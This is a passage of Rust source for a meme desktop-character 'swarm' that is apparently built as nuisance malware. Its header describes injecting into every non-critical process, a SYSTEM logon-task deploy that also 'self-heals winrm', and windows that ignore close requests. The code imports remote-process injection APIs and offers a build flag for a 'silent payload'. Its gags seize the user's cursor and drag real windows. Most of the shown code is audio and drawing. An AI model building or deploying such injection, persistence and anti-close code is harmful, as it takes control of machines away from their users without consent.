//! Tung Tung Tung Sahur — an (un)closable desktop swarm.
//!
//! Modes:
//!   sahur.exe            join the swarm: race for the session's master mutex,
//!                        or attach as a dormant member
//!   sahur.exe --stop     writes the kill file; every member exits (<=10s)
//!   sahur.exe --deploy   interactive-session deploy: clear the kill file,
//!                        inject_all into every non-critical process
//!   sahur.exe --deploy-system  session-0 / SYSTEM deploy (run from the
//!                        SahurStart logon task): self-heal winrm, clear the
//!                        kill file, inject_all; new sessions are picked up
//!                        by the periodic sweep
//!
//! Members cannot be closed by normal means: no exit UI, WM_CLOSE ignored,
//! Alt+F4 ignored. Operator cleanup: `sahur.exe --stop`.

#![allow(non_snake_case)]
#![allow(static_mut_refs)]

use core::ffi::c_void;
use std::f32::consts::PI;
/// The character/meme/activity registry: the table-driven framework that
/// new characters, memes, and activities are added to (see `registry.rs`).
pub mod registry;

// ----------------------------------------------------------------- consts ----

type HWND = *mut c_void;
type HDC = *mut c_void;

const W: i32 = 256;
const H: i32 = 384;

const WS_POPUP: u32 = 0x8000_0000;
const WS_VISIBLE: u32 = 0x1000_0000;
const WS_EX_LAYERED: u32 = 0x0008_0000;
const WS_EX_TRANSPARENT: u32 = 0x0000_0020; // click-through
const WS_EX_TOOLWINDOW: u32 = 0x0000_0080;
const WS_EX_TOPMOST: u32 = 0x0000_0008;
const CS_DBLCLKS: u32 = 0x0008;

const WM_DESTROY: u32 = 0x0002;
const WM_QUERYENDSESSION: u32 = 0x0011;
const WM_CLOSE: u32 = 0x0010;
const WM_TIMER: u32 = 0x0113;
const WM_SYSCOMMAND: u32 = 0x0112;
const SC_CLOSE: usize = 0xF060;
const WM_MOUSEMOVE: u32 = 0x0200;
const WM_LBUTTONDOWN: u32 = 0x0201;
const WM_LBUTTONUP: u32 = 0x0202;
const WM_LBUTTONDBLCLK: u32 = 0x0203;
const WM_RBUTTONUP: u32 = 0x0205;

const SWP_NOSIZE: u32 = 0x0001;
const SWP_NOACTIVATE: u32 = 0x0010;
const SWP_NOZORDER: u32 = 0x0004;
const ULW_ALPHA: u32 = 0x0002;
const AC_SRC_OVER: u32 = 0x00;
const AC_SRC_ALPHA: u8 = 0x01;

const BI_RGB: u32 = 0;
const DIB_RGB_COLORS: u32 = 0;
const WAVE_FORMAT_PCM: u16 = 1;
const WHDR_DONE: u32 = 0x0000_0001;
const SPI_GETWORKAREA: u32 = 0x0030;

pub const KILL_FILE: &str = r"C:\ProgramData\sahur.die";

/// Debug log (feature `debug`, on by default): appended by every mode
/// (exe deploy, injected members, DLL attach) so the swarm's state machine
/// is observable on the target. Build with `--no-default-features` for a
/// silent payload; the call sites are unchanged and no log file is written.
#[cfg(feature = "debug")]
pub fn dlog(msg: &str) {
    use std::io::Write;
    let ts = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_secs())
        .unwrap_or(0);
    if let Ok(mut f) = std::fs::OpenOptions::new()
        .create(true).append(true).open(r"C:\Windows\Temp\sahur.log")
    {
        let _ = writeln!(f, "[{ts}] pid {} {msg}", std::process::id());
    }
}

#[cfg(not(feature = "debug"))]
pub fn dlog(_msg: &str) {}

#[repr(C)]
struct RECT { left: i32, top: i32, right: i32, bottom: i32 }
#[repr(C)]
struct POINT { x: i32, y: i32 }

#[repr(C)]
struct MSG {
    hwnd: HWND, message: u32, wparam: usize, lparam: isize,
    time: u32, pt: POINT, private: u32, pad: u32,
}

#[repr(C)]
struct WNDCLASSW {
    style: u32, lpfnWndProc: unsafe extern "system" fn(HWND, u32, usize, isize) -> isize,
    cbClsExtra: i32, cbWndExtra: i32, hInstance: HWND, hIcon: HWND, hCursor: HWND,
    hbrBackground: HWND, lpszMenuName: *const u16, lpszClassName: *const u16,
}

#[repr(C)]
struct BITMAPINFOHEADER {
    biSize: u32, biWidth: i32, biHeight: i32, biPlanes: u16, biBitCount: u16,
    biCompression: u32, biSizeImage: u32, biXPelsPerMeter: i32, biYPelsPerMeter: i32,
    biClrUsed: u32, biClrImportant: u32,
}

#[repr(C)]
struct BITMAPINFO { bmiHeader: BITMAPINFOHEADER, bmiColors: [u32; 3] }

#[repr(C)]
struct BLENDFUNCTION {
    blend_op: u8, blend_flags: u8, source_const_alpha: u8, alpha_format: u8,
}

#[repr(C)]
struct WAVEFORMATEX {
    wFormatTag: u16, nChannels: u16, nSamplesPerSec: u32, nAvgBytesPerSec: u32,
    nBlockAlign: u16, wBitsPerSample: u16, cbSize: u16,
}

#[repr(C)]
#[derive(Clone, Copy)]
struct WAVEHDR {
    lpData: *mut u8, dwBufferLength: u32, dwBytesRecorded: u32, dwUser: usize,
    dwFlags: u32, dwLoops: u32, lpNext: *mut c_void, reserved: usize,
}

#[repr(C)]
struct LOGFONTW {
    lfHeight: i32, lfWidth: i32, lfEscapement: i32, lfOrientation: i32, lfWeight: i32,
    lfItalic: u8, lfUnderline: u8, lfStrikeOut: u8, lfCharSet: u8, lfOutPrecision: u8,
    lfClipPrecision: u8, lfQuality: u8, lfPitchAndFamily: u8,
    lfFaceName: [u16; 32],
}

#[repr(C)]
struct RECTF { x: f32, y: f32, w: f32, h: f32 }

#[repr(C)]
struct WTS_SESSION_INFOW {
    session_id: u32, winstation: *mut u16, state: u32,
}

#[repr(C)]
struct PROCESSENTRY32W {
    dwSize: u32, cntUsage: u32, th32ProcessID: u32, th32DefaultHeapID: usize,
    th32ModuleID: u32, cntThreads: u32, th32ParentProcessID: u32,
    pcPriClassBase: i32, dwFlags: u32, szExeFile: [u16; 260],
}
#[link(name = "user32")]
extern "system" {
    fn RegisterClassW(class: *const WNDCLASSW) -> u16;
    fn CreateWindowExW(exstyle: u32, classname: *const u16, name: *const u16, style: u32,
        x: i32, y: i32, w: i32, h: i32, parent: HWND, menu: HWND, inst: HWND, param: *mut c_void) -> HWND;
    fn DefWindowProcW(hwnd: HWND, msg: u32, wp: usize, lp: isize) -> isize;
    fn GetMessageW(msg: *mut MSG, hwnd: HWND, min: u32, max: u32) -> i32;
    fn TranslateMessage(msg: *const MSG) -> i32;
    fn DispatchMessageW(msg: *const MSG) -> isize;
    fn PostQuitMessage(code: i32);
    fn SetTimer(hwnd: HWND, id: usize, ms: u32, cb: usize) -> usize;
    fn GetCursorPos(pt: *mut POINT) -> i32;
    fn SetWindowLongPtrW(hwnd: HWND, index: i32, value: isize) -> isize;
    fn GetWindowLongPtrW(hwnd: HWND, index: i32) -> isize;
    fn SetWindowPos(hwnd: HWND, after: HWND, x: i32, y: i32, w: i32, h: i32, flags: u32) -> i32;
    fn SetCursorPos(x: i32, y: i32) -> i32;
    fn EnumWindows(cb: *const c_void, l: isize) -> i32;
    fn IsWindowVisible(hwnd: HWND) -> i32;
    fn IsIconic(hwnd: HWND) -> i32;
    fn ShowWindow(hwnd: HWND, cmd: i32) -> i32; // 6 = SW_MINIMIZE
    fn GetWindowRect(hwnd: HWND, r: *mut RECT) -> i32;
    fn GetClassNameW(hwnd: HWND, s: *mut u16, n: i32) -> i32;
    fn UpdateLayeredWindow(hwnd: HWND, hdc_dst: HDC, dst: *mut POINT, size: *mut POINT,
        hdc_src: HDC, src: *mut POINT, key: u32, blend: *const BLENDFUNCTION, flags: u32) -> i32;
    fn GetDC(hwnd: HWND) -> HDC;
    fn ReleaseDC(hwnd: HWND, hdc: HDC) -> i32;
    fn CreatePopupMenu() -> HWND;
    fn AppendMenuW(menu: HWND, flags: u32, id: usize, text: *const u16) -> i32;
    fn TrackPopupMenu(menu: HWND, flags: u32, x: i32, y: i32, reserved: i32, hwnd: HWND, rect: *const RECT) -> i32;
    fn SetForegroundWindow(hwnd: HWND) -> i32;
    fn DestroyWindow(hwnd: HWND) -> i32;
    fn SetCapture(hwnd: HWND) -> HWND;
    fn ReleaseCapture() -> i32;
    fn SystemParametersInfoW(action: u32, param: u32, out: *mut c_void, winini: u32) -> i32;
    fn GetModuleFileNameW(module: HWND, buf: *mut u16, size: u32) -> u32;
}

#[link(name = "gdi32")]
extern "system" {
    fn CreateDIBSection(hdc: HDC, info: *const BITMAPINFO, usage: u32, bits: *mut *mut c_void,
        section: *mut c_void, offset: u32) -> HWND;
    fn CreateCompatibleDC(hdc: HDC) -> HDC;
    fn SelectObject(hdc: HDC, obj: HWND) -> HWND;
}

#[link(name = "kernel32")]
extern "system" {
    fn GetModuleHandleW(name: *const u16) -> HWND;
    fn Sleep(ms: u32);
    fn VirtualAllocEx(h: *mut c_void, addr: *mut c_void, size: usize, alloc_type: u32, protect: u32) -> *mut c_void;
    fn WriteProcessMemory(h: *mut c_void, base: *const c_void, buf: *const c_void, size: usize, written: *mut usize) -> i32;
    fn CloseHandle(h: *mut c_void) -> i32;
    fn GetTickCount() -> u32;
    fn OpenMutexW(access: u32, inherit: i32, name: *const u16) -> *mut c_void;
    fn WaitForSingleObject(h: *mut c_void, ms: u32) -> u32;
    fn CreateToolhelp32Snapshot(flags: u32, pid: u32) -> *mut c_void;
    fn Process32FirstW(h: *mut c_void, entry: *mut PROCESSENTRY32W) -> i32;
    fn Process32NextW(h: *mut c_void, entry: *mut PROCESSENTRY32W) -> i32;
    fn OpenProcess(access: u32, inherit: i32, pid: u32) -> *mut c_void;
    fn CreateRemoteThread(h: *mut c_void, attr: *mut c_void, stack: usize,
        start: *mut c_void, param: *mut c_void, flags: u32, tid: *mut u32) -> *mut c_void;
    fn CreateThread(attr: *mut c_void, stack: usize, start: usize,
        param: *mut c_void, flags: u32, tid: *mut u32) -> *mut c_void;
    fn IsWow64Process(h: *mut c_void, wow: *mut i32) -> i32;
    fn GetCurrentProcessId() -> u32;
    fn ProcessIdToSessionId(pid: u32, sid: *mut u32) -> i32;
    fn GetProcAddress(h: *mut c_void, name: *const u8) -> *mut c_void;
    fn GetExitCodeThread(h: *mut c_void, code: *mut u32) -> i32;
    fn CreateMutexW(attr: *mut c_void, initial_owner: i32, name: *const u16) -> *mut c_void;
    fn GetModuleHandleExW(flags: u32, addr: *const c_void, module: *mut *mut c_void) -> i32;
    fn FreeLibraryAndExitThread(module: *mut c_void, code: u32);
    fn ExitThread(code: u32);
    fn GetLastError() -> u32;
}


#[link(name = "winmm")]
extern "system" {
    fn waveOutOpen(out: *mut HWND, dev: u32, fmt: *const WAVEFORMATEX, cb: usize,
        inst: usize, flags: u32) -> u32;
    fn waveOutPrepareHeader(h: HWND, hdr: *mut WAVEHDR, size: u32) -> u32;
    fn waveOutWrite(h: HWND, hdr: *mut WAVEHDR, size: u32) -> u32;
    fn waveOutUnprepareHeader(h: HWND, hdr: *mut WAVEHDR, size: u32) -> u32;
    fn mciSendStringW(cmd: *const u16, ret: *mut u16, retlen: u32, cb: *mut c_void) -> u32;
}

/// self-healing audio: if the music stopped (audiosrv restart, dead MCI
/// graph) re-open it; if a waveOut write ever failed, re-init the synth.
/// Also refreshes the MCI graph against current endpoints every 30 min.
static mut AUDIO_CHECK_T: f32 = 0.0;
static mut BGM_UPTIME: f32 = 0.0;
static mut HEAL_BACKOFF: f32 = 0.0;   // seconds until the next heal attempt
static mut HEAL_TRIES: u32 = 0;        // consecutive failed heals -> backoff

unsafe fn audio_health(dt: f32) {
    // backoff: retrying MCI against a wedged RDP audio endpoint more often
    // than every ~30 s wedges the whole RDP connection (graphics channels
    // included — found the hard way: the session went black). Retry fast
    // once, then 30 s, 2 min, capped at 5 min.
    if HEAL_BACKOFF > 0.0 {
        HEAL_BACKOFF -= dt;
        return;
    }
    AUDIO_CHECK_T += dt;
    BGM_UPTIME += dt;
    if AUDIO_CHECK_T < 5.0 { return; }
    AUDIO_CHECK_T = 0.0;
    // the waveOut device dying is the most reliable sign the audio stack
    // restarted (audiosrv killed) — rebuild everything, even if MCI still
    // claims "playing" on a stale graph
    let wave_died = WAVE_OUT.is_null();
    let status = wstr("status sahurbgm mode");
    let mut buf = [0u16; 64];
    mciSendStringW(status.as_ptr(), buf.as_mut_ptr(), 64, core::ptr::null_mut());
    let s = String::from_utf16_lossy(&buf);
    let playing = s.starts_with("playing") && !wave_died;
    if !playing || BGM_UPTIME > 1800.0 {
        let refresh = BGM_UPTIME > 1800.0; // scheduled graph refresh, not a fault
        bgm_stop();
        bgm_start();
        BGM_UPTIME = 0.0;
        // measure success by the MCI status probe right after the restart
        mciSendStringW(status.as_ptr(), buf.as_mut_ptr(), 64, core::ptr::null_mut());
        let s2 = String::from_utf16_lossy(&buf);
        if refresh || (s2.starts_with("playing") && !WAVE_OUT.is_null()) {
            HEAL_TRIES = 0;
            HEAL_BACKOFF = 0.0;
        } else {
            HEAL_TRIES += 1;
            HEAL_BACKOFF = [30.0, 120.0, 300.0][(HEAL_TRIES - 1).min(2) as usize];
            dlog(&format!("bgm: heal failed x{}, backing off {:.0}s", HEAL_TRIES, HEAL_BACKOFF));
        }
        dlog(if wave_died {
            "bgm: heal (stack restart)"
        } else if s.starts_with("playing") {
            "bgm: graph refresh"
        } else {
            "bgm: heal"
        });
    }
    if wave_died {
        sound_init();
    }
}

// GDI+ flat API
#[link(name = "gdiplus")]
extern "system" {
    fn GdiplusStartup(token: *mut usize, input: *const u64, output: *mut c_void) -> i32;
    fn GdipCreateBitmapFromScan0(w: i32, h: i32, stride: i32, format: i32,
        scan0: *mut u8, bitmap: *mut *mut c_void) -> i32;
    fn GdipGetImageGraphicsContext(image: *mut c_void, graphics: *mut *mut c_void) -> i32;
    fn GdipCreateSolidFill(color: u32, brush: *mut *mut c_void) -> i32;
    fn GdipDeleteBrush(brush: *mut c_void) -> i32;
    fn GdipCreatePath(mode: i32, path: *mut *mut c_void) -> i32;
    fn GdipAddPathArcI(path: *mut c_void, x: i32, y: i32, w: i32, h: i32,
        start: f32, sweep: f32) -> i32;
    fn GdipClosePathFigure(path: *mut c_void) -> i32;
    fn GdipFillPath(g: *mut c_void, brush: *mut c_void, path: *mut c_void) -> i32;
    fn GdipDrawPath(g: *mut c_void, pen: *mut c_void, path: *mut c_void) -> i32;
    fn GdipDeletePath(path: *mut c_void) -> i32;
    fn GdipCreatePen1(color: u32, width: f32, unit: i32, pen: *mut *mut c_void) -> i32;
    fn GdipDeletePen(pen: *mut c_void) -> i32;
    fn GdipTranslateWorldTransform(g: *mut c_void, dx: f32, dy: f32, order: i32) -> i32;
    fn GdipDrawImageRectRectI(g: *mut c_void, image: *mut c_void,
        dstx: i32, dsty: i32, dstw: i32, dsth: i32,
        srcx: i32, srcy: i32, srcw: i32, srch: i32,
        srcunit: i32, attrs: *mut c_void, callback: usize, cbdata: *mut c_void) -> i32;
    fn GdipRotateWorldTransform(g: *mut c_void, angle: f32, order: i32) -> i32;
    fn GdipScaleWorldTransform(g: *mut c_void, sx: f32, sy: f32, order: i32) -> i32;
    fn GdipBeginContainer2(g: *mut c_void, state: *mut u32) -> i32;
    fn GdipEndContainer(g: *mut c_void, state: u32) -> i32;
    fn GdipCreateFontFromLogfontW(hdc: HDC, lf: *const LOGFONTW, font: *mut *mut c_void) -> i32;
    fn GdipDeleteFont(font: *mut c_void) -> i32;
    fn GdipDrawString(g: *mut c_void, s: *const u16, len: i32, font: *mut c_void,
        rect: *const RECTF, format: *mut c_void, brush: *mut c_void) -> i32;
}

#[link(name = "wtsapi32")]
extern "system" {
    fn WTSEnumerateSessionsW(handle: *mut c_void, reserved: usize, version: u32,
        info: *mut *mut WTS_SESSION_INFOW, count: *mut u32) -> i32;
    fn WTSFreeMemory(mem: *mut c_void);
}


// ----------------------------------------------------------------- utils ----

fn argb(a: u8, r: u8, g: u8, b: u8) -> u32 {
    ((a as u32) << 24) | ((r as u32) << 16) | ((g as u32) << 8) | b as u32
}

fn wstr(s: &str) -> Vec<u16> {
    s.encode_utf16().chain(std::iter::once(0)).collect()
}

// deterministic-ish rng for behavior variety
static mut RNG: u32 = 0x9E3779B9;
fn rnd() -> f32 {
    unsafe {
        let mut x = RNG;
        x ^= x << 13; x ^= x >> 17; x ^= x << 5;
        RNG = x;
        (x as f64 / u32::MAX as f64) as f32
    }
}

fn pick<'a>(list: &[&'a str]) -> &'a str {
    list[(rnd() * list.len() as f32) as usize % list.len()]
}

// ------------------------------------------------------------------ app  ----

#[derive(Clone, Copy, PartialEq)]
enum State {
    Idle { t: f32 },
    Walk { t: f32, dir: f32 },
    Poke { t: f32 },
    Grab,
    Fall,
    Landed { t: f32 },
    Solo { t: f32, next: f32 },
    Stare { t: f32, phase: u32 },
    Escalate,
    Bonk { t: f32 },
    Runaway { t: f32, dir: f32 },
    Flip { t: f32 },
    Sleep { t: f32 },
    // desktop-goose gags (rare, mischief-timer driven)
    StealCursor { t: f32 },                       // drag the user's cursor around
    DragWindow { t: f32, target: HWND, dir: f32 }, // drag a real window
    CarryNote { t: f32 },                          // carry a paper note, then drop it
    Bombing { t: f32 },                            // bombardillo: hover & release payload
    Dash { t: f32, dx: f32, dy: f32 },             // tralalero: full-screen speed dash
    ShowPicture { t: f32 },                        // presents a meme picture window
    Chase { t: f32 },                              // follows the real cursor around
}

use crate::registry::{Kind, Gag, RolloutSlot, CHARACTERS, MEMES};

struct App {
    kind: Kind,
    face_left: bool,
    x: f32, y: f32,
    vx: f32, vy: f32,
    prev_x: f32,
    state: State,
    walk_phase: f32,
    step_t: f32,
    blink_t: f32,
    blinking: f32,
    bubble: Option<(String, f32)>,
    bother: u32,
    grab_off: (f32, f32),
    tilt: f32,
    sx: f32, sy: f32,
    bat_angle: f32,
    angry: f32,
    idle_total: f32,
    ground: f32,
    screen_w: f32,
    alt: f32,      // bombardillo's cruising altitude (others ignore it)
    home_x: f32, // preferred lane so the three characters stay spread out
    kill_check: u32,
    mischief_t: f32, // countdown to the next desktop-goose gag
    carry: HWND,     // note window currently held (null = none)
}

static mut WINDOWS_LEFT: i32 = 0; // buddy windows alive; message loop ends at zero

fn work_area() -> (f32, f32) {
    unsafe {
        let mut r = RECT { left: 0, top: 0, right: 0, bottom: 0 };
        SystemParametersInfoW(SPI_GETWORKAREA, 0, &mut r as *mut RECT as *mut c_void, 0);
        ((r.right - r.left) as f32, r.bottom as f32)
    }
}

// --------------------------------------------------------------- sounds  ----

const SAMPLE_RATE: u32 = 22050;
const TUNG_LEN: usize = 2205; // ~100ms
const N_BUFS: usize = 8;

static mut WAVE_OUT: HWND = core::ptr::null_mut();
static mut SND_BUFS: [[u8; TUNG_LEN * 2]; N_BUFS] = [[0u8; TUNG_LEN * 2]; N_BUFS];
static mut SND_HDRS: [WAVEHDR; N_BUFS] = [WAVEHDR {
    lpData: core::ptr::null_mut(), dwBufferLength: 0, dwBytesRecorded: 0, dwUser: 0,
    dwFlags: 0, dwLoops: 0, lpNext: core::ptr::null_mut(), reserved: 0 }; N_BUFS];

unsafe fn sound_init() {
    let fmt = WAVEFORMATEX {
        wFormatTag: WAVE_FORMAT_PCM, nChannels: 1, nSamplesPerSec: SAMPLE_RATE,
        nAvgBytesPerSec: SAMPLE_RATE * 2, nBlockAlign: 2, wBitsPerSample: 16, cbSize: 0,
    };
    let mut h: HWND = core::ptr::null_mut();
    let rc = waveOutOpen(&mut h, 0xFFFF, &fmt, 0, 0, 0); // WAVE_MAPPER
    if rc == 0 { WAVE_OUT = h; }
    for i in 0..N_BUFS {
        SND_BUFS[i] = [0u8; TUNG_LEN * 2];
        SND_HDRS[i].lpData = SND_BUFS[i].as_mut_ptr();
    }
}

// ------------------------------------------------- background music ----
// "ITALIAN BRAINROT MUSICAL" (DJ Tralalero Tralala), 128 kbps MP3, played on
// repeat via MCI for the life of each session's master. Written once to
// ProgramData; the MCI alias is per-process, so each session's master has
// its own player routed to that session's audio.
const BGM_MP3: &[u8] = include_bytes!("../assets/bgm.mp3");
const BGM_PATH: &str = r"C:\ProgramData\sahur_bgm.mp3";

unsafe fn bgm_start() {
    if !std::path::Path::new(BGM_PATH).exists() {
        let _ = std::fs::write(BGM_PATH, BGM_MP3);
    }
    let open = wstr(&format!(r#"open "{BGM_PATH}" type mpegvideo alias sahurbgm"#));
    let rc1 = mciSendStringW(open.as_ptr(), core::ptr::null_mut(), 0, core::ptr::null_mut());
    let play = wstr("play sahurbgm repeat");
    let rc2 = mciSendStringW(play.as_ptr(), core::ptr::null_mut(), 0, core::ptr::null_mut());
    dlog(&format!("bgm: start open={rc1} play={rc2}"));
}

unsafe fn bgm_stop() {
    let close = wstr("close sahurbgm");
    let rc = mciSendStringW(close.as_ptr(), core::ptr::null_mut(), 0, core::ptr::null_mut());
    dlog(&format!("bgm: stop rc={rc}"));
}

/// Bedug-style drum thump: decaying sine sweeping down + a click transient.
unsafe fn play_tung(pitch: f32, vol: f32) {
    if WAVE_OUT.is_null() { return; }
    let mut idx = usize::MAX;
    for i in 0..N_BUFS {
        if SND_HDRS[i].dwFlags & WHDR_DONE != 0 {
            waveOutUnprepareHeader(WAVE_OUT, &mut SND_HDRS[i], size_of::<WAVEHDR>() as u32);
            SND_HDRS[i].dwFlags = 0;
            idx = i;
            break;
        }
        if SND_HDRS[i].dwBufferLength == 0 {
            idx = i;
            break;
        }
    }
    if idx == usize::MAX { return; } // all busy, skip this beat
    let buf = &mut SND_BUFS[idx];
    let f0 = 170.0 * pitch;
    let f1 = 70.0 * pitch;
    for n in 0..TUNG_LEN {
        let t = n as f32 / SAMPLE_RATE as f32;
        let dur = TUNG_LEN as f32 / SAMPLE_RATE as f32;
        let env = (1.0 - t / dur).powi(3);
        let freq = f0 + (f1 - f0) * (t / dur);
        let mut s = (2.0 * PI * freq * t).sin() * env;
        if n < 90 { s += (rnd() * 2.0 - 1.0) * 0.5 * (1.0 - n as f32 / 90.0); } // click
        let v = (s * vol * 32767.0).clamp(-32767.0, 32767.0) as i16;
        buf[n * 2] = v as u8;
        buf[n * 2 + 1] = (v >> 8) as u8;
    }
    let hdr = &mut SND_HDRS[idx];
    hdr.dwBufferLength = (TUNG_LEN * 2) as u32;
    hdr.dwFlags = 0;
    waveOutPrepareHeader(WAVE_OUT, hdr, size_of::<WAVEHDR>() as u32);
    if waveOutWrite(WAVE_OUT, hdr, size_of::<WAVEHDR>() as u32) != 0 {
        // dead audio stack (audiosrv was killed/restarted) — flag it so
        // audio_health() re-inits the device against the new endpoints
        WAVE_OUT = core::ptr::null_mut();
    }
}

// -------------------------------------------------------------- drawing  ----

const PIXFMT_PARGB: i32 = 0xE200B;

static mut MEM_DC: HDC = core::ptr::null_mut();
static mut DIB: HWND = core::ptr::null_mut();
static mut BITMAP: *mut c_void = core::ptr::null_mut(); // wraps our DIB memory
static mut SPRITES: [*mut c_void; CHARACTERS.len()] = [core::ptr::null_mut(); CHARACTERS.len()]; // GDI+ bitmap per Kind
static mut PICS: [*mut c_void; MEMES.len()] = [core::ptr::null_mut(); MEMES.len()]; // meme picture bitmaps


static mut GFX: *mut c_void = core::ptr::null_mut();    // graphics on the bitmap
static mut GDIPLUS_TOKEN: usize = 0;
static mut DIB_BITS: *mut c_void = core::ptr::null_mut(); // DIB pixel buffer

unsafe fn render_init() -> bool {
    let input: [u64; 3] = [1, 0, 0]; // GdiplusStartupInput { GdiplusVersion: 1, rest null }
    if GdiplusStartup(&mut GDIPLUS_TOKEN, input.as_ptr(), core::ptr::null_mut()) != 0 { return false; }

    let info = BITMAPINFO {
        bmiHeader: BITMAPINFOHEADER {
            biSize: size_of::<BITMAPINFOHEADER>() as u32,
            biWidth: W, biHeight: -H, biPlanes: 1, biBitCount: 32,
            biCompression: BI_RGB, biSizeImage: 0, biXPelsPerMeter: 0, biYPelsPerMeter: 0,
            biClrUsed: 0, biClrImportant: 0,
        },
        bmiColors: [0; 3],
    };
    let screen = GetDC(core::ptr::null_mut());
    let mut bits: *mut c_void = core::ptr::null_mut();
    DIB = CreateDIBSection(screen, &info, DIB_RGB_COLORS, &mut bits,
        core::ptr::null_mut(), 0);
    DIB_BITS = bits; // pixel buffer; DIB itself is the HBITMAP handle
    if DIB.is_null() {
        ReleaseDC(core::ptr::null_mut(), screen);
        return false;
    }
    MEM_DC = CreateCompatibleDC(screen);
    ReleaseDC(core::ptr::null_mut(), screen);
    if SelectObject(MEM_DC, DIB).is_null() { return false; }

    let mut bitmap: *mut c_void = core::ptr::null_mut();
    if GdipCreateBitmapFromScan0(W, H, W * 4, PIXFMT_PARGB, bits as *mut u8,
        &mut bitmap) != 0 { return false; }
    BITMAP = bitmap;
    let mut g: *mut c_void = core::ptr::null_mut();
    if GdipGetImageGraphicsContext(bitmap, &mut g) != 0 { return false; }
    GFX = g;
    // character sprites (GDI+ objects, single-threaded use only)
    for (i, def) in CHARACTERS.iter().enumerate() {
        let (blob, sw, sh) = def.sprite;
        let mut bmp: *mut c_void = core::ptr::null_mut();
        if GdipCreateBitmapFromScan0(sw, sh, sw * 4, PIXFMT_PARGB,
            blob.as_ptr() as *mut u8, &mut bmp) != 0 { return false; }
        SPRITES[i] = bmp;
    }
    // meme pictures for the ShowPicture gag
    for (i, meme) in MEMES.iter().enumerate() {
        let mut bmp: *mut c_void = core::ptr::null_mut();
        if GdipCreateBitmapFromScan0(meme.w, meme.h, meme.w * 4, PIXFMT_PARGB,
            meme.blob.as_ptr() as *mut u8, &mut bmp) != 0 { return false; }
        PICS[i] = bmp;
    }
    true
}

unsafe fn present(hwnd: HWND) {
    let screen = GetDC(core::ptr::null_mut());
    let mut dst = POINT { x: 0, y: 0 };
    let mut size = POINT { x: W, y: H };
    let mut src = POINT { x: 0, y: 0 };
    let blend = BLENDFUNCTION {
        blend_op: AC_SRC_OVER as u8, blend_flags: 0, source_const_alpha: 255, alpha_format: AC_SRC_ALPHA,
    };
    UpdateLayeredWindow(hwnd, screen, &mut dst, &mut size, MEM_DC, &mut src,
        0, &blend, ULW_ALPHA);
    ReleaseDC(core::ptr::null_mut(), screen);
}

/// present with an explicit window size (used by the small note windows)
unsafe fn present_sized(hwnd: HWND, w: i32, h: i32) {
    let screen = GetDC(core::ptr::null_mut());
    let mut dst = POINT { x: 0, y: 0 };
    let mut size = POINT { x: w, y: h };
    let mut src = POINT { x: 0, y: 0 };
    let blend = BLENDFUNCTION {
        blend_op: AC_SRC_OVER as u8, blend_flags: 0, source_const_alpha: 255, alpha_format: AC_SRC_ALPHA,
    };
    UpdateLayeredWindow(hwnd, screen, &mut dst, &mut size, MEM_DC, &mut src,
        0, &blend, ULW_ALPHA);
    ReleaseDC(core::ptr::null_mut(), screen);
}

unsafe fn solid(color: u32) -> *mut c_void {
    let mut b: *mut c_void = core::ptr::null_mut();
    GdipCreateSolidFill(color, &mut b);
    b
}

unsafe fn pen(color: u32, width: f32) -> *mut c_void {
    let mut p: *mut c_void = core::ptr::null_mut();
    GdipCreatePen1(color, width, 2 /*UnitPixel*/, &mut p);
    p
}

unsafe fn round_path(x: i32, y: i32, w: i32, h: i32, r: i32) -> *mut c_void {
    let mut path: *mut c_void = core::ptr::null_mut();
    GdipCreatePath(0, &mut path);
    let rr = r.clamp(0, (w / 2).min(h / 2));
    let d = rr * 2;
    if d > 0 {
        GdipAddPathArcI(path, x, y, d, d, 180.0, 90.0);
        GdipAddPathArcI(path, x + w - d, y, d, d, 270.0, 90.0);
        GdipAddPathArcI(path, x + w - d, y + h - d, d, d, 0.0, 90.0);
        GdipAddPathArcI(path, x, y + h - d, d, d, 90.0, 90.0);
        GdipClosePathFigure(path);
    }
    path
}

unsafe fn fill_round_rect(g: *mut c_void, color: u32, x: i32, y: i32, w: i32, h: i32, r: i32) {
    let path = round_path(x, y, w, h, r);
    let b = solid(color);
    GdipFillPath(g, b, path);
    GdipDeleteBrush(b);
    GdipDeletePath(path);
}

unsafe fn stroke_round_rect(g: *mut c_void, color: u32, width: f32, x: i32, y: i32, w: i32, h: i32, r: i32) {
    let path = round_path(x, y, w, h, r);
    let p = pen(color, width);
    GdipDrawPath(g, p, path);
    GdipDeletePen(p);
    GdipDeletePath(path);
}

unsafe fn draw_text(g: *mut c_void, s: &str, x: f32, y: f32, size: f32, color: u32) {
    let mut lf = LOGFONTW {
        lfHeight: -(size as i32), lfWidth: 0, lfEscapement: 0, lfOrientation: 0,
        lfWeight: 700, lfItalic: 0, lfUnderline: 0, lfStrikeOut: 0, lfCharSet: 0,
        lfOutPrecision: 0, lfClipPrecision: 0, lfQuality: 0, lfPitchAndFamily: 0,
        lfFaceName: [0; 32],
    };
    let face = wstr("Comic Sans MS");
    lf.lfFaceName[..face.len() - 1].copy_from_slice(&face[..face.len() - 1]);
    let hdc = GetDC(core::ptr::null_mut());
    let mut font: *mut c_void = core::ptr::null_mut();
    if GdipCreateFontFromLogfontW(hdc, &lf, &mut font) != 0 {
        ReleaseDC(core::ptr::null_mut(), hdc);
        return;
    }
    ReleaseDC(core::ptr::null_mut(), hdc);
    let ws = wstr(s); // utf16 + nul, alive across the call
    let rect = RECTF { x, y, w: 400.0, h: size * 2.5 };
    let b = solid(color);
    GdipDrawString(g, ws.as_ptr(), (ws.len() - 1) as i32, font, &rect,
        core::ptr::null_mut(), b);
    GdipDeleteBrush(b);
    GdipDeleteFont(font);
}

/// Draw the character. Feet anchor at window (W/2, H-12). Up = -y.
unsafe fn draw_character(g: *mut c_void, app: &App, bmp: *mut c_void, sw: i32, sh: i32) {
    let mut container: u32 = 0;
    GdipBeginContainer2(g, &mut container);
    GdipTranslateWorldTransform(g, W as f32 / 2.0, (H - 12) as f32, 0);
    GdipRotateWorldTransform(g, app.tilt, 0);
    GdipScaleWorldTransform(g, app.sx, app.sy, 0);
    if app.face_left {
        GdipScaleWorldTransform(g, -1.0, 1.0, 0);
    }
    // gentle walk bob so the static sprite still feels alive
    if let State::Walk { .. } = app.state {
        GdipScaleWorldTransform(g, 1.0, 1.0 + (app.walk_phase).sin().abs() * 0.035, 0);
    }
    // sprite drawn with its bottom-center at the feet anchor
    GdipDrawImageRectRectI(g, bmp, -sw / 2, -sh, sw, sh, 0, 0, sw, sh,
